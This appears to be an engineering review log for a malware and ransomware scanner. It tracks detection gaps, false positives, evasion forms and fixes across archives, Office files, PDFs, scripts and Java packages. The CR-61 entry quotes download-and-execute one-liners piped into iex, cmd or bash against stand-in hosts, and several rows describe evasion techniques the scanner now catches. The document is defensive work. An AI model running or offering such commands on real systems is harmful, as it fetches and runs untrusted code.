| S-Y4 (encryptor strings) | `Ransomware_Encryptor_Target_Extensions` matches a program-shaped string set (user-data extensions, crypto and file-walk APIs, "readme", "decrypt") that a backup tool could also hold | The rule's inputs are identical for both; the harmless example was constructed here, not found |
| S-Y4 (services, tradeoff) | Service-only `net stop` / `sc stop` coverage restored, High 65 on the two added inert fixtures; backup pre-freeze also returns High 65 | Identical observable service inhibition cannot establish intent; the false positive remains explicit, without an administrator whitelist |

All three were re-scored at `b6966f8` with unchanged results. Concrete policy
options with their coverage and false-positive tradeoffs (P1 to P3) are in the
[task brief](tasks/review-items-2026-11-17.md#2-detection-policy-proposals-s-y1-s-y4-for-approval-not-implemented);
none is implemented. On 2026-12-27 the decision was to keep the existing
40, 65 and 65 points until stronger evidence is available. See section 42
of the [verification matrix](VERIFICATION_MATRIX.md).

### Residuals of fixed items

- **L-E5:** macOS now tracks observed descendants by native lifetime identity
  and signals with kernel generation checks, including new sessions. CR-78
  retries a refused token after exec within the same lifetime. CR-85
  preserves the first identity between polls and rejects a zero version.
  CR-121 tracks a new helper of the same worker that reuses an observed
  number. Unobserved
  detached/reparented descendants, discovery overflow, unsupported APIs and
  teardown races remain limits. A bounded probe on 2026-11-17 confirmed the
  first: a helper whose parent exits before the first discovery pass survives. Linux session escapes and Windows need platform
  work; real Tesseract/poppler remain unverified. See the local-validation brief.
- **I-6, M26:** the cooperative bounds are best effort (a name lookup, a dripped
  answer, redirects or a proxy can outlast them); the guarantee is the worker's scan
  limit. Completed VirusTotal/LLM answers are now retained by coordinated snapshots
  (focused regressions and the final safe suite at `72aa761` passed on macOS). The intel
  service's own requests can continue after a worker stops waiting.

## 3. Suspicions, not confirmed

| ID | Description | Status |
|---|---|---|
| S-01 | A crafted DMG could make 7-Zip write outside the extraction folder | CR-84. Existing streamed extraction with 7-Zip passed the local link and traversal checks, with 41 DMG and package tests passing. No new extraction change. |
| S-03 | Concurrent canary checks race on the last signature | CR-84. An older clean result could clear a newer trip and repeat an alert. Serialize verification and comparison per scanner. Two alerts became one in the controlled race. |
| S-04 | `requirements.lock` does not install on Python 3.9 | CR-84. Reproduced on Python 3.9.13. At least 30 current pins require newer Python. A replacement lock is blocked on unavailable offline dependencies. The 3.9 CI exception remains. |
| H-03, OOM-H | Nested containers keep each level in memory; XAR TOC and pypdf memory hypotheses | CR-84. Peak memory remains unmeasured. High-memory tests need an isolated environment. The existing XAR range check (`e68d50a`) removes one path. |
| SU-1 to SU-4 | API token from the environment with trailing white space never matches; spooled upload files after an interrupted form; per-address limits behind a Kubernetes Service; deep JSON to intel giving 500 | CR-82. Whitespace already fails at startup. Truncated uploads and JSON recursion reproduced and corrected. A shared address still shares one limit. The example uses local traffic policy. No new cluster run. |
| RV-S6 | Canary watcher `running` checks only that an observer exists; a webhook redirect counted as delivered (and its body read unbounded); an empty canary registry disarming canaries; an alert whose channels are all disabled marked sent | CR-83 and CR-84. Reproduced and corrected false receipts, redirect handling, a dead observer reporting active and loss of known canaries. Both saved lists can still be lost before startup. |
| RV-I1 | Intel capabilities are kept for the life of an `IntelClient`, so a restarted intel with another LLM model would keep the old model in the cache key | CR-22 already expires capabilities at 300 seconds and invalidates failures. CR-82 verified the model change at expiry. Stale state remains possible within that interval. |
| B4-O2 | olefile's `loadfat` follows a DIFAT chain `num_fat_sectors`-times even when it repeats one sector | Measured (bounded, 512-byte sectors): memory linear, about 124 KB per repeat; time quadratic (40 repeats 0.21 s, 160 repeats 4.05 s, 19.9 MiB). Far too slow to match B4's 4 GB in 11 to 17 s; bounded by the scan time limit. Not patched (another private olefile method). olefile's directory read is already bounded: it cuts the FAT to the file |
| RV-S5 | The outbox writes without `fsync`; a power loss could leave an empty file | CR-83. Missing file sync confirmed. Sync now precedes replacement and directory sync is best effort on POSIX. Failure injection retained the prior record. No power-loss experiment. |

## 4. Deferred improvements (not started on purpose)

The other twelve I-1 file types; I-2 ordering for mail attachments; automatic lock updates
(Dependabot, or a workflow that opens a PR; done as the `lock-refresh` workflow in part 5.5, PR #87, merged); replacing `httpx` for the Starlette
test-client warning (a dependency change); shipping the placeholder fuzzy-signature
sample in a wheel (it matches nothing). From the repository audit (RA-5, RA-6 in its
[brief](tasks/repository-audit-2026-11-18.md); RA-9 and RA-10 are done as RV-12 and RV-3):
three screenshots no document references, two unused GUI helpers kept for `gui`'s import
surface. From the repair pass: TX-1 was approved and fixed (section 1); the printable-strings limits it left out are reported since TX-2 (section 1). From the second pass (outbox items done in part 5.3, PR #85, merged): outbox caps and permanent-error classification (intel
403/422, webhook 4xx are retried for 24 h; intel's 429 gets exponential backoff), wall-clock
expiry, leftover `.alert.*.tmp` files, `chmod 0700` on a user-chosen outbox folder; refusing a
non-ASCII API token at start-up; deriving the proxy cap from `AEGIS_API_MAX_UPLOAD_MB` (the last two done in part 5.4, PR #86, merged).

## 5. Verification that needs another platform or service

The current matrix, by platform and service, is [VERIFICATION_MATRIX](VERIFICATION_MATRIX.md).

- **CI:** `tests` (Ubuntu, Windows, macOS; Python 3.9 and 3.12), `quality` and
  `docker` pass on main at the 4.8.0 release commit `da7d6c9`, and the release
  workflow built and signed 4.8.0 from it (VERIFICATION_MATRIX section 17 for the
  merge; section 18 for this review). The daily audit (I-3) runs only on GitHub.
  CI shows the suite passes on those platforms; it does not exercise the
  platform-specific items below beyond what the tests cover.
- **Windows:** RV-1 and RA-1 (the Kubernetes tests; procedure in VERIFICATION_MATRIX section 5), M2, M9, M20, M24 (what mail clients and archive tools save), M30
  names, L-A5 order, L-E6 (only a stand-in kernel32 was used), the Job Object path for
  L-E5, worker pipes (M18), toasts, containment, autostart.
- **Linux:** the suite passes in CI; worker session escapes (L-E5) are not covered.
- **Docker:** `deploy/check-deployment.sh`, M26 through intel (and intel's own CAPE
  requests, which continue after a worker stops waiting), M27, I-B3, the L-B4
  image, backup scripts on real volumes, D22/D23.
- **Real services and programs:** a real CAPE server (M26, M34), VirusTotal and a real
  LLM (I-6, L-L1), Tesseract and poppler (L-E5), SMTP, webhook receivers, S3; the GUI
  on a display (M28, L-C6, L-G1, L-E9, M30).
- **Hardware:** Linux and Windows ARM64, macOS Intel (no runner).
- **Kubernetes (optional deployment, `deploy/kubernetes/`):** `verify-cluster.sh`
  passed every check on kind clusters with kindnet (one node 2026-12-05, two nodes
  2026-12-07) and Calico, and at the base resources on GitHub-hosted runners with
  Calico and Cilium, each with `local-path` and `csi-driver-host-path`: admission,
  the API server accepting the manifests, NetworkPolicy enforcement, `fsGroup`,
  probes, shutdown during a scan, resource use, `content-update.sh` and certificate
  rotation (VERIFICATION_MATRIX sections 32 to 36). Still unverified: managed
  clusters (EKS, GKE, AKS), other network plugins and other CSI drivers. The image's
  `find` (used by the analysis start command) is not checked on its own; `sh` ran.
- **Corpora:** a benign corpus for M29, M32 and S-Y1 to S-Y4 (only synthetic
  examples were used: `tests/fp_examples.py`, `tests/sy_examples.py`); real-sample
  evaluation in the VM (detection rate unmeasured).

## 6. Owner decisions

- The M26 "not enough time to submit" threshold: less than one 15 s poll left after
  the margin. **Unchanged; local virtual-clock measurements support retaining it pending real latency evidence and an owner policy decision.**
- The documented ambiguities in section 2 (S-Y1, the encryptor strings, the S-Y4
  service tradeoff): accept, choose one of the proposals P1 to P3, or decide with
  a benign admin-script and backup-tool corpus.
- How CI should run on this branch (a pull request would also start the restricted
  Atheris campaigns; a push plus manual dispatch would not).
- Exit code 2's three meanings and the IMAP fetch retry: kept as they are.
- When to drop Python 3.9 (kept for now).
- **K8S-1:** decided 2026-11-19 (option E, approved and implemented as K8S-1 in
  section 1). Remaining: its runtime verification, below.
- Whether to run `deploy/kubernetes/verify-cluster.sh` on a dedicated test cluster.

## 7. Code review 2026-12-07 (CR-1 to CR-37), and later findings (CR-38, CR-39)

Found in Stages 1 to 3 of the [code review plan](tasks/code-review-and-development-2026-12-07.md);
each row there (section 12) has the location, the evidence and the proposed fix, and the
[verification matrix](VERIFICATION_MATRIX.md) section 39 has the runs. All are fixed and in main
(PRs #77 to #88, merged 2026-12-09 and 2026-12-10; CR-38 with PR #156, 2026-12-19), except
CR-39, which comes with PR #159. On
2026-12-08 the owner approved fixing, in principle, anything that misses malicious input or
works wrongly; on 2026-12-08 the owner said to continue with the batches below (decision 5).

| ID | Category | Short description | Batch |
|---|---|---|---|
| CR-6 | defect (false positive) | one TLSH match alone gives `High` 72, also on text documents | 4.1, fixed in PR #77 (merged) |
| CR-7 | defect | random-byte content is flagged but reads `partial` | 4.1, fixed in PR #77 (merged) |
| CR-8 | defect (missed malicious) | the full injection import chain scores only 20 | 4.1, fixed in PR #77 (merged) |
| CR-9 | defect (missed malicious) | prompt injection hidden in HTML is not seen as hidden | 4.1, fixed in PR #77 (merged); the reader is linear on every Python (the stdlib `HTMLParser` hung CI on 3.9.13 and 3.12.10) |
| CR-10 | defect (missed malicious) | an executable in an ISO scores like one in a ZIP | 4.1, fixed in PR #77 (merged) |
| CR-12 | defect (missed malicious) | scanned PDFs get OCR only when an LLM is on | 4.1, fixed in PR #77 (merged) |
| CR-32 | weakness (missed malicious) | the folder monitor skips look-alike scanner folders in the temp folder | 4.1, fixed in PR #77 (merged); the record is `engine/own_temp.py` so workers do not load every detector |
| CR-35 | weakness (missed malicious, partial) | very deep MIME nesting stops the mail analyzer | 4.1, fixed in PR #77 (merged) |
| CR-26 | defect | weight overrides are not checked for value (NaN, negative, text) | 4.2, fixed in PR #78 (merged) |
| CR-27 | defect | a CAPE severity that is not an integer raises | 4.2, fixed in PR #78 (merged) |
| CR-28 | defect | LLM replies: `"false"` read as suspicious, NaN confidence, unbounded explanation | 4.2, fixed in PR #78 (merged) |
| CR-29 | defect | ML `entropy_tail` reads the wrong part of large files | 4.2, fixed in PR #78 (merged) |
| CR-33 | weakness | worker reply number checks: huge integers, score range | 4.2, fixed in PR #78 (merged) |
| CR-34 | weakness | header-only hash import empties the hash layer; CLI and start-up entry gaps | 4.2, fixed in PR #78 (merged) |
| CR-24 | defect | measurement tools accept missing folders and bad labels | 4.2, fixed in PR #78 (merged) |
| CR-1 | defect | an unreadable scan folder still reads as a full scan | 4.3, fixed in PR #79 (merged) |
| CR-13 | defect | two incomplete reasons name the wrong cause | 4.3, fixed in PR #79 (merged) |
| CR-15 | weakness | `--remove-canaries` summary hides kept canaries | 4.3, fixed in PR #79 (merged) |
| CR-16 | weakness | only a CHM gap sends an incomplete-scan notice | 4.3, fixed in PR #79 (merged) |
| CR-17 | defect | output failures do not change the exit code | 4.3, fixed in PR #79 (merged) |
| CR-18 | defect | mailbox attachment names hold a temporary folder | 4.3, fixed in PR #79 (merged) |
| CR-11 | defect | `virustotal_api_url` is not used | 4.4, fixed in PR #80 (merged) |
| CR-14 | weakness | `keystore` and `quarantine` folders are 0755 | 4.4, fixed in PR #80 (merged) |
| CR-19 | defect | `--background` has no SIGTERM handler | 4.4, fixed in PR #80 (merged) |
| CR-21 | defect | `aegis-api` leaves worker folders on SIGTERM | 4.4, fixed in PR #80 (merged) |
| CR-22 | defect | intel capabilities are kept for the life of the process | 4.4, fixed in PR #80 (merged) |
| CR-30 | weakness | GUI: unchecked VirusTotal link, `OverflowError` in settings, `imap:` "Open folder" | 4.4, fixed in PR #80 (merged) |
| CR-36 | weakness | containment can stop a reused pid (start time not compared) | 4.4, fixed in PR #80 (merged) |
| CR-31 | weakness | `restore.sh` deletes before it validates; backup archive modes; write probe | 4.5, fixed in PR #81 (merged) |
| CR-23 | defect | `gui_tour.py` captures other windows on macOS | 4.5, fixed in PR #81 (merged) |
| CR-37 | defect | GUI Logs page opens scrolled sideways; the start of each line is hidden | 4.5, fixed in PR #81 (merged) |
| CR-38 | defect (lost recovery) | a half-encrypted file was kept as the good copy when the best-effort source could not name its writer; a restored timestamp hid a partly encrypted file (found 2026-12-18, Windows CI) | fixed on `fix/demo-recovery-missed-file` (2026-12-19) |
| CR-39 | defect (privacy) | `gui_tour.py` could still save another application's window: the check added for CR-23 accepts any picture with enough dark pixels, so a dark window in front passed (found 2026-12-22 on macOS; the pictures were deleted, none left the machine) | PR #159 (2026-12-22): macOS is asked for the app's own window by its number; other systems take pictures only in CI |
| CR-25 | gap | documented install fails on macOS with Python 3.14 (yara-python build) | 4.5, fixed in PR #81 (merged) |
| CR-20 | improvement | test homes are never removed | 4.5, fixed in PR #81 (merged) |
| CR-2 | improvement | Starlette test client deprecation (`httpx`) | 4.5, fixed in PR #81 (merged) |
| CR-3 | improvement | tests for the least-covered modules | 4.5, fixed in PR #81 (merged) |
| CR-4 | improvement | `.tar` and `.gz` are not unpacked | 5.1, done in PR #83 (merged) |
| CR-5 | improvement | `profile_layers.py` rounds to 0.01 s | 5.2, done in PR #84 (merged) |

## 8. Detection accuracy (2026-12-22, CR-40 and later)

Part 2 of the owner's request of 2026-12-22: "improve the detection accuracy through code or
YARA rules", then "if they are not there, add them, and correct any mistake". Found by
scanning about 400 harmless generated files that imitate known techniques, and 15,932
ordinary files that were already on the development Mac (programs, packages and system
files). Runs, tables and limits: [verification matrix](VERIFICATION_MATRIX.md), section 41.

### Installed-file review (2026-12-28)

| ID | Category | Short description | State |
|---|---|---|---|
| CR-87 | suspected false positives | review both installed-file draws, including the original alarms, before changing package scores | [inventory](ALARM_REVIEW.md) on `fix/detection-gaps`. The two residual compressed tar alarms concern a launcher and a native executable. Twenty others are JARs. |
| CR-88 | false positive risk | a Java launch declaration alone cannot distinguish an immediate return from a program with system calls | [static class review](ALARM_REVIEW.md) on `fix/detection-gaps`. Score only fully accounted return or fixed console output at 10. Retain program evidence on other code and incomplete scans. |
| CR-89 | false positive | a JavaScript tool label and a separate URL property were scored as a download | [Review of link fields](ALARM_REVIEW.md) on `fix/detection-gaps`. Recheck isolated claims against the original fields and other commands. The script finding remains. |
| CR-90 | gap (missed content) | project evidence could hide standalone launchers, including when one file counted twice | [Archive program review](ALARM_REVIEW.md) on `fix/detection-gaps`. Count distinct supporting kinds for programs. Keep forwarding batch files and standalone Mach-O executables visible. |
| CR-91 | gap (missed content) | ordinary archive selection omitted 6,253 Java class records across two installed-file draws | Stream classes under an independent count, byte, time and workspace budget. The parent archive limits and findings remain in force. |
| CR-92 | gap (explanation) | Java references and calls did not indicate a path from a launcher, initializer or callback | Follow bounded package-local method edges, preserve possible calls when dispatch is uncertain and retain evidence locations. No point changes. |
| CR-93 | gap (explanation) | Invocation evidence lacked arguments and mistook one loop iteration for all of them | Track bounded JVM values, join agreeing paths, retain unknown arguments and show only limited summaries. |
| CR-94 | gap (explanation) | Java API co-occurrence did not show a shared value or the order of operations | Trace bounded operand and file provenance. Report connected operations separately from capabilities, including unresolved execution routes. |
| CR-95 | gap (explanation) | Java reports confused method references and supporting operations with actual actions, and omitted coverage detail | Attribute program points separately from linked code, abilities and incomplete reads. Keep legacy result fields and points. |
| CR-96 | not adopted | a lower score for a small launcher that only lists a folder | None of the 20 packages that alarm meets the rule, so it would add code without a use. Kept outside the repository. |
| CR-97 | gap (evidence) | the destination of a datagram and a file saved from a socket were not followed in Java code | Follow literal addresses and ports through packets and connected sockets, and treat socket input like a download. No points changed. |
| CR-98 | gap (evasion) | a ZIP file or zipped document whose records contradict each other was refused or read in part, while unpackers open it. 13 of 20 such forms cost imitated attacks their alarm | One tolerant reader for archives and documents, `engine/zip_reader.py`, on `fix/detection-gaps` ([section 41](VERIFICATION_MATRIX.md)). Every reading of a member is kept, the real content counts, damage is reported as partial. No points changed. |
| CR-99 | gap (evasion) | a JAR can declare or store the class that Java starts in ways the scanner did not follow: 15 of 22 forms had no point | Follow the launcher of the JDK: last of two equal lines, folder entries, classes for one version of Java, agents, preloaders, other files that hold classes. All 22 have the 35 points of a program. |
| CR-100, CR-101 | gap (evasion) | an entry that calls itself a link, folder, device or unknown kind was skipped, and one damaged entry hid the rest of an archive, mostly with the status `complete` | Entries with content are scanned like files; readers of our own for tar, 7z lists, ISO 9660, UDF and RAR headers; damage is reported as partial. |
| CR-102, CR-111 | gap (evasion) | a RAR, ZIP, 7z or tar file under the ending of another kind was `complete` with no point, also in mails and archives; RAR was reported as supported without its codec | Archives are chosen by their content; both kinds are read where ending and content differ; `--capabilities` tells the truth. |
| CR-103 | false positive | a script in a folder of a Java library gave the points of a program in an archive | 10 points when every class was read and none can start or load anything ([review](ALARM_REVIEW.md)). Alarms on 1,002 ordinary packages: 20 to 12, none new. |
| CR-104 | false positive | classes used up the places of the full scan and then counted as skipped | Classes come last and count as read once the class reader has read them. |
| CR-105, CR-112 | gap (missed) | the classes of a package without a program were not read, so a malicious plug-in or mod had no point; code from the network and names put together were not followed | Classes of every scanned package are read; connected dangerous actions, code that is loaded from the network and hidden names give 35. None in 1,002 ordinary packages. |
| CR-106, CR-109 | gap (missed) | hidden NTFS streams and older file versions in RAR files were not listed (CVE-2025-8088); with `bsdtar` alone no compressed RAR member was read | Both are unpacked and scanned; a stream that leads out of the folder counts as path traversal. |
| CR-107, CR-108 | false positive | an archive whose first file is a PDF was called a disguised PDF; a cut Office file was called encrypted | The mark of the archive counts first; a missing end is damage, not encryption. |
| CR-110 | gap (evasion) | damaged and disguised PDF files, and files with two versions, that viewers open were read by their table only: 20 of 73 forms had no point | One reading for every version that Chrome, macOS or poppler show, `detectors/pdf_reader.py`. 899 ordinary files unchanged. |
| CR-113 | gap (evasion) | macros, templates and hidden orders were missed when a document had another ending or was one text (web archive, flat XML, SYLK) | One answer to "which document is this" for all checks, and readers for the three kinds that are one text. |
| CR-114 | gap (missed) | a formula that starts a program in a list, SYLK, XML or web table was found in one of 24 forms | One reader for all of them, 60 or 70 points. 5,614 ordinary files unchanged. |
| CR-115 | gap (evasion, load) | a macro whose source was damaged or emptied ended `complete` with no point; 1 KB could keep the scanner busy for 28 s | Bounded readers for source and compiled part; what is not read makes the scan partial. |
| CR-116 | gap (evasion) | a thousand chained entries in an old document or mail ended every reader with an error | The entries are walked with a list instead of recursion. |
| CR-117 | gap (evasion) | Words in front of a hidden download command in a script, page or settings file switched the rule off. | The command is looked for in the whole line, whatever stands in front of it. |
| CR-118 | gap (evasion) | A phishing or smuggling page got no finding as UTF-16, under `.xht`, `.shtm` or `.mht`, or when a script wrote it from escapes or base64. A copied command in escapes or base64 passed too. | Pages are recognised by their content and read in the form in which a browser shows them; texts that a script writes or copies are decoded first. |
| CR-119 | gap | A ransom demand was recognised in `.txt` files only, and a weaker rule replaced the stronger finding (40 points instead of 60). | The demand counts in web pages, documents, mails and files without an ending too; the stronger finding stays. |
| CR-122 | gap (evasion) | Filler, a second copy, split code or an odd class form switched the finding of connected Java actions off. | Actions are connected across the whole package; what an attacker can make unreadable is reported as `java_unread_code` (35). |
| CR-123 | gap (evasion) | Eleven YARA rules did not look at files above a size limit, so filler behind a script or shortcut was enough. | The eleven rules have no size limit any more; two rules keep theirs because of ordinary files, two because nothing can be measured, the two macro rules for raw text. |
| CR-124 | gap (evasion) | A program in a `.vhd` or `.vhdx` got no finding when the disk was larger than 100 MiB on paper, held exFAT, or one partition entry or one copy of a header was odd. | Disks are read block by block; a fault costs the part that it stands in and is reported; exFAT has a reader of its own. |
| CR-125 | gap (evasion) and false alarm | Links to the number of a server in another spelling, remote templates written `http:\\host` and RTF templates in escapes passed. A Word document made from a template on the same disk got 70 points. | One module reads addresses as a browser does, and all checks use it. Paths on the same disk and servers of the own network are no remote template. |
| CR-126 | gap (evasion) | One bit in the header ("there is another part") or an odd header field kept a CAB, ARJ or ACE archive closed. A second header could still lead 7-Zip to a neighbouring file. | Such archives are read and called incomplete; an odd cabinet goes to 7-Zip as a private copy that names no other file. |
| CR-127 | bug, hostile input (Python 3.9) | py7zr 1.0.0, the last version for Python 3.9, never ends on some 7z archives: 20 of 800 ordinary ones with an unknown password, and archives of 45 bytes that claim too much. | `add_checks` ends such reading; the archive is called incomplete. Later versions of the library look themselves. |
| CR-130 | gap (evasion) | Python 3.12.16, 3.13.18 and 3.14.11 no longer call the methods that CR-101 replaced, so an odd number in a TAR header hid the entry again. Older versions took a file with a long name for a folder when its header looked like one. | Both pairs of methods are replaced, and an entry of the oldest kind with content is read as a file. |
| CR-131 | bug, hostile input (Windows, from CR-124) | The temporary copy of a virtual disk was filled with zeros to its size on paper, up to 64 TB. | The copy keeps its gaps; its size comes from one byte at its end. |
| CR-133 | gap (evasion) | Macro sheets, hidden text and pictures with QR codes were looked for under the usual names of the parts. With another name or folder a workbook with an Excel 4.0 macro sheet fell from 55 points to 0, a document with hidden text from 65 to 0. | The first element of a part says what it is, for macro sheets also the lists of types and links. |
| CR-134 | gap | The text of a document was read from its plain paragraphs. A ransom demand in a table, a text box, a header or in a page that Word imports got 0 points instead of 40. | All text that a reader sees is read. Imported web pages, web archives and texts are scanned as files. |
| CR-135 | bug, hostile input | Nothing limited the total of the parts of a document. A file of 22 KiB took 5.6 s, one of 219 KiB 54 s, and the time grew with the size. | One check reads at most 100 MiB of a document and calls the rest unread. Parts without a DOCTYPE go through a parser that is four times as fast. |
| CR-136 | gap (missed malicious), false positive | Of a registry file (`.reg`) only the Run keys were read. The same change that gives a batch file 25 to 68 points gave 0: the protection switched off, a program at another start place, a dangerous command in any key. A remark behind a value hid also a Run entry. A script that puts back the ordinary `Userinit` value got 25. | Every change of the file goes through the rules for `reg add` and `reg delete`, and the commands in its values through those for scripts. Remarks and continued lines are read. |

### Detection and runtime work

| ID | Category | Short description | State |
|---|---|---|---|
| CR-40 | gap (missed malicious) | folder scans and the monitor chose files by extension only: shortcuts, consoles and twelve types that a layer reads were not on the list, a program under another name was passed over, and a list saved by an older version kept new types out | fixed on `feat/detection-accuracy` |
| CR-41 | defect (missed malicious; false positive) | `invoice.pdf.exe` alone in a folder got nothing for its name; `Aspose.Pdf.dll` in an archive or a message counted as a lure | fixed on `feat/detection-accuracy` |
| CR-42 | gap (missed malicious) | a program, script or shortcut packed in a Word, Excel, PowerPoint or RTF document was not looked at: `Clean` | fixed on `feat/detection-accuracy` |
| CR-43 | gap (missed malicious) | a file attached to a PDF was not looked at: `Clean` | fixed on `feat/detection-accuracy` |
| CR-44 | gap (missed malicious) | exploit and link objects were known only in the plain text of an RTF file: hidden by spaces, or inside a `.docx`, `.xlsx`, `.doc` or `.xls`, they were `Clean` | fixed on `feat/detection-accuracy` |
| CR-45 | gap (missed malicious) | a PDF that starts a command or opens its attachment was `Medium` like any PDF with an automatic script; one that reaches for a Windows share was `Clean` | fixed on `feat/detection-accuracy` |
| CR-46 | gap (missed malicious) | a DDE field or link that starts a command, a slide that runs one, a ribbon that loads a document from an address, and an RTF file packed in a Word file were not looked at: `Clean` | fixed on `feat/detection-accuracy` |
| CR-47 | gap (missed malicious) | a command written in pieces was missed: carets, quotes and `set` variables in batch files, formats, XOR, aliases and compressed data in PowerShell, junk and letter codes in JScript and VBScript, and a program in the data of a script. 36 of 45 spellings of two commands were below `High`, 23 of them `Clean` | fixed on `feat/detection-accuracy` |
| CR-48 | gap (missed malicious; false positive) | the script layer knew few commands and not what they are told. Of 90 harmful commands from public technique lists 57 were `Clean`: Defender switched off through the registry or its service, most downloads by tools of Windows, passwords, every shell script. Of 61 ordinary scripts eight were `Medium` or more, six of them `Critical`: for example a backup rotation, and one that switches Defender on. Found with it in the reader of CR-47: packed texts were unpacked without a bound (3.6 GB for a prepared script, more than a worker may use) | fixed on `feat/detection-accuracy` |
| CR-49 | bug (disturbs other programs; CI failures taken for slow machines) | on Windows, without administrator rights, the live protection asked the Restart Manager who has a file open. That opens the file for itself alone for a moment: 11 of 1,000 saves by replacing failed beside an encryptor, and the encryptor of two tests died before it could be stopped. On a busy computer Windows let the guard wait, so that it looked five times as long | fixed on `feat/detection-accuracy` |
| CR-50 | bug (the wrong program stopped; missed malicious) | the only program with an open file in a folder was taken for the writer. With two documents open in an editor the encryptor was named in 0 of 70 runs on Windows and the editor in 50. On a Windows file server a colleague with an open document was cut off; the list of protected programs never matched on Windows; a protected folder behind a link matched nothing | fixed on `feat/detection-accuracy` |
| CR-51 | bug (recovery) | without administrator rights a file that an ordinary program saved never got into the recovery store, so a recovery brought back an old version | fixed on `feat/detection-accuracy` |
| CR-52 | false positive | of 2,884 ordinary scripts for Windows from six public collections 39 got 25 points or more, 26 of them `High` or `Critical`. Twelve of them do nothing of the kind: the YARA rule for download cradles was content with the word "powershell" and a download anywhere in a file, `http://name.com` was taken for a program, a typed parameter for a start, and reading or cleaning the Run key for writing it | fixed on `feat/detection-accuracy` |
| CR-53 | security (log flooding, file content in a log) | what a library says about a file in a scan process went to the error channel, which is the container's log on a server, in full and without a limit. pypdf repeats the broken line in its warning, also in 7.4.2: a PDF of 3.7 KB wrote a million lines (47 MB) in 12 seconds, one of 40 KB a single line of 40 MB; `docker-compose.yml` keeps 50 MB of that log. The data policy says that no log has file content. A message over 16 MB in the program's own log cost the file all its log lines. Found while CVE-2026-150312 was measured | fixed on `feat/detection-accuracy` |
| CR-54 | gap (missed malicious; false positive) | nothing read the content of a Windows shortcut (`.lnk`), one of the usual first steps of an attack by mail: 14 of 32 imitated attack commands and 32 of 38 tricks of the shortcut itself were `Clean`, among them a command behind 400 blanks, a target on a server of a stranger and a program carried behind the end. Every scan ended as `unsupported`. The one YARA rule for shortcuts gave `High` to six of 101 ordinary ones. Next to it: the app said "Nothing found" beside a check that had opened a harmful file | fixed on `feat/detection-accuracy` |
| CR-55 | false positive (price of CR-54); gap (missed malicious) | ordinary shortcuts were `High` 60 or 65: to a program in Temp or `C:\Users\Public`, to one on a server with a public number, and the shortcut of a portable program in its archive. Who made a shortcut was not asked. Found with it: an ISO, RAR or 7z that shows a shortcut and hides the program beside it was only `Medium` 35, like any archive with a program; the attribute "hidden" was not read | fixed on `fix/false-alarms` |
| CR-56 | false positive | an archive with any program or script in it was `Medium` 35, whatever else it held: 40 of 40 imitations of ordinary software and 390 of 867 archives from the caches of Homebrew, npm, pip and of installed programs. Whether the program came alone or with the files of its software was not asked | fixed on `fix/false-alarms` |
| CR-57 | false positive; gap (missed malicious); security (memory) | an archive with more than 100 MB of content was a "ZIP bomb" (`High`) of which nothing was unpacked or named, and so was one with another archive past its 500th member. Every link in a ZIP, 7z, RAR or ISO was an "escape" (`Critical`), in a tar every link with `..`: 17 of 867 ordinary archives had one of the two. An unsafe path after the 500th name was not seen, and a `.tgz` of 0.6 MB with one enormous header took 2.2 GB of memory | fixed on `fix/false-alarms` |
| CR-58 | false positive; gap (missed malicious) | olevba's words counted wherever they stood: "run" in a remark, `Application.Run`, `CreateObject` for a list of names. Microsoft's own Excel add-ins were `Critical` (90 files), `Medium` (30) and `Low` (30), Solver even for "VBA stomping" because of one odd name, and 30 of 42 everyday macros were `Medium` or higher. 26 of 72 imitations of attacks were below `High` for want of a word: a program written to the disk, a start with Windows, an encrypted folder, DDE, WMI | fixed on `fix/false-alarms` |
| CR-59 | gap (missed malicious) | the price of CR-58: a macro that starts by itself and deletes a document, copies documents to another computer, deletes the workbook or mails it had no finding of its own (`Low` 22), and `Chr(46) & "bat"` hid the ending of a program. Found on the way: every check had its own list of Office endings. Macros were never read in `.xla .xlt .pot .pps .ppa .sldm .dotx .xltx .potx .ppsx` (`Clean` 0, `complete`), and a program, a remote template or encrypted content under `.xlam .ppam .sldm .xla .xlm .ppa` was `Clean` or `Low` | fixed on `fix/macro-actions` |
| CR-60 | false positive | the desktop app called a `Low` file "suspicious", with the sign of a warning, while no alert is sent for one; 519 of 15,932 ordinary files are `Low`. 90 of Microsoft's own Excel add-ins were among them only because an add-in starts by itself, which is what it is for | fixed on `fix/macro-actions` |
| CR-61 | false positive; gap (missed malicious) | the official installer of a well-known program counted like any download that is run at once, and `redis.eval(`, `connection.Execute(` and "to execute the command" as hidden code: ten versions of the npm package `claude-mem` were `Critical` 85, and `install-scoop.ps1`, `install-chocolatey.ps1` and Chocolatey's `Start-Sandbox.ps1` `High` 65. Found on the way: a download that is run at once was missed when its address has no `http://` in front (`irm example.test/a \| iex` `Low` 20, `curl example.test/a \| cmd` and `curl 203.0.113.9/a \| bash` `Clean`) and when a Node.js program pipes it from a server without a name into `bash` (`Low` 20) | fixed on `fix/macro-actions` |
| CR-62 | false positive | a PDF stream with a wrong checksum was called encrypted although all its data are whole: colour profiles that Mac OS X 10.6 wrote (Apple's `Stop.pdf` and `Beginning.pdf`, `High` 70). So was a ZIP file whose list lacks a checksum that the entry itself has (packages of Adobe AIR, `High` 70). `PDF_AutoLaunch_Action` found `/AA` and `/JS` in the letters of packed pictures (Apple's `cursor.pdf`, `Medium` 40) | fixed on `fix/macro-actions` |
| CR-63 | gap (missed malicious) | a gzip file was recognised by two bytes, and one encrypted file in 65,536 begins with them by chance: an encrypted document was `Low` 15 (wrong format), an encrypted `.txt` `Clean`, live protection did not count it, and the recovery store kept it as a good copy. Found because the random bytes of `tests/test_recovery.py` began so on GitHub's Windows machine | fixed on `fix/macro-actions` |
| CR-64 | false positive | decorative SVG containers and intact small PDF colour profiles with repeated padding were called active or encrypted | corrected on `fix/detection-gaps` |
| CR-65 | false positive | identifiers looked like Bitcoin addresses, distant parts of reference manuals formed a demand, and backup receipts with a recovery key looked like ransom notes | corrected on `fix/detection-gaps` |
| CR-66 | false positive | separate command options and lists of names in patterns counted as PowerShell download and execution | corrected on `fix/detection-gaps` |
| CR-67 | false positive | an ordinary package could count as a delivered executable. The initial fix accepted comments and empty companion files. Require the full module shape or consistency of the package hashes, and ignore only actually empty installation placeholders | rechecked on `fix/detection-gaps` against the independent set, standalone programs still count (CR-56) |
| CR-68 | gap (missed malicious) | Windows descriptors and spreadsheet formulas could request a launch or a remote resource without a signal, including in archives | checked on `fix/detection-gaps`, ordinary RunOnce follow-up in CR-72 |
| CR-69 | gap (missed malicious) | browser byte arrays, clipboard lures, encoded redirects and external form posts lacked delivery context | corrected on `fix/detection-gaps` for static, literal evidence |
